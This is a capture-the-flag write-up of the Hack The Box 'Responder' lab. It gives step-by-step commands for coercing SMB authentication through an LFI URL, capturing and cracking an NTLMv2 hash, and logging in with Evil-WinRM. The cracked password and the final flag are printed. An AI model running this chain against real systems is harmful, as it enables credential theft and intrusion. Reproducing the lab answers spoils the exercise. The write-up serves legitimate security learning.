# Responder-HackTheBox-Cybersecurity-Learning-Journey
I solved Responder on Hack The Box! 


# HackTheBox - Responder

> **Difficulty:** Very Easy  
> **Platform:** HackTheBox Starting Point  
> **OS:** Windows  
> **Skills Learned:** LFI, SMB Poisoning, NTLMv2 Capture, Hash Cracking, Evil-WinRM, Windows Enumeration

---

# 📌 Overview
The goal of this machine is to exploit a Local File Inclusion (LFI) vulnerability to coerce the target into authenticating to our SMB server, capture the NTLMv2 hash using Responder, crack it offline, and gain administrative access to the Windows machine.

---

# 🛠️ Tools Used
- OpenVPN
- Responder
- Hashcat
- Evil-WinRM
- RockYou Wordlist
- Linux Networking Utilities

---

# 🌐 Step 1: Connect to HackTheBox VPN
```bash
sudo openvpn yourfile.ovpn
Verify:
ip a show tun0

Expected:

inet 10.10.x.x
🖥️ Step 2: Configure Host Resolution

Edit:

sudo nano /etc/hosts

Add:

TARGET_IP unika.htb

Example:

10.129.197.224 unika.htb
Verify:
ping unika.htb
curl http://unika.htb
📥 Step 3: Install Latest Responder
git clone https://github.com/lgandx/Responder.git
cd Responder
Install dependencies:
sudo apt install python3-netifaces python3-aioquic -y
⚙️ Step 4: Confirm SMB Server is Enabled
grep -i smb Responder.conf

Expected:

SMB = On
🚀 Step 5: Launch Responder
sudo python3 Responder.py -I tun0

Expected:

[+] SMB server [ON]
[+] Listening for events...
🌍 Step 6: Exploit LFI to Trigger SMB Authentication

Open in browser:

http://unika.htb/?page=//YOUR_VPN_IP/somefile

Example:

http://unika.htb/?page=//10.10.14.147/somefile
🔐 Step 7: Capture NTLMv2 Hash

Responder output:

[SMB] NTLMv2-SSP Username : RESPONDER\Administrator
[SMB] NTLMv2-SSP Hash     : Administrator::RESPONDER:...
💾 Step 8: Save Hash
nano newhash.txt

Paste full hash.

🔓 Step 9: Crack Hash
hashcat -m 5600 newhash.txt /usr/share/wordlists/rockyou.txt -O
Cracked Credentials:
Username: Administrator
Password: badminton
🧰 Step 10: Install Evil-WinRM
sudo apt install ruby-full build-essential -y
sudo gem install evil-winrm
🖥️ Step 11: Gain Remote Shell
evil-winrm -i TARGET_IP -u Administrator -p badminton

Example:

evil-winrm -i 10.129.197.224 -u Administrator -p badminton
🔎 Step 12: Locate Flags
Get-ChildItem -Path C:\ -Recurse -Include user.txt,root.txt,flag.txt -ErrorAction SilentlyContinue

Found:

C:\Users\mike\Desktop\flag.txt
🏁 Step 13: Read Final Flag
type C:\Users\mike\Desktop\flag.txt
🚩 Final Flag
ea81b7afddd03efaa0945333ed147fac
⚡ Full Attack Chain
sudo openvpn yourfile.ovpn
ip a show tun0

sudo nano /etc/hosts
# Add:
# TARGET_IP unika.htb

ping unika.htb
curl http://unika.htb

git clone https://github.com/lgandx/Responder.git
cd Responder

sudo apt install python3-netifaces python3-aioquic -y

grep -i smb Responder.conf

sudo python3 Responder.py -I tun0

# Trigger LFI:
# http://unika.htb/?page=//YOUR_VPN_IP/somefile

nano newhash.txt

hashcat -m 5600 newhash.txt /usr/share/wordlists/rockyou.txt -O

sudo apt install ruby-full build-essential -y
sudo gem install evil-winrm

evil-winrm -i TARGET_IP -u Administrator -p badminton

Get-ChildItem -Path C:\ -Recurse -Include user.txt,root.txt,flag.txt -ErrorAction SilentlyContinue

type C:\Users\mike\Desktop\flag.txt
🛠️ Troubleshooting
VPN Connected but Target Unreachable
Reset machine on HTB
Update /etc/hosts
Port 53 Conflict
sudo systemctl stop systemd-resolved
Responder Dependency Issues
sudo apt install python3-netifaces python3-aioquic -y
Evil-WinRM Missing
sudo gem install evil-winrm
📚 Key Lessons
LFI can be leveraged for SMB authentication theft
NTLMv2 hashes can often be cracked quickly using strong wordlists
DNS and VPN troubleshooting are critical
Responder remains highly effective for Windows credential capture
Evil-WinRM provides powerful post-exploitation access
🧠 Professional Takeaway

This machine provided practical experience in:

Web exploitation
SMB poisoning
Password cracking
Windows privilege access
End-to-end penetration testing workflow

Responder is an excellent beginner box for understanding credential interception and real-world attack chains.
```


 #HackTheBox #HTB #CyberSecurity #EthicalHacking #InfoSec #PenTesting
My LinkedIn link:[https://www.linkedin.com/feed/update/urn:li:activity:7461539302792142848/]








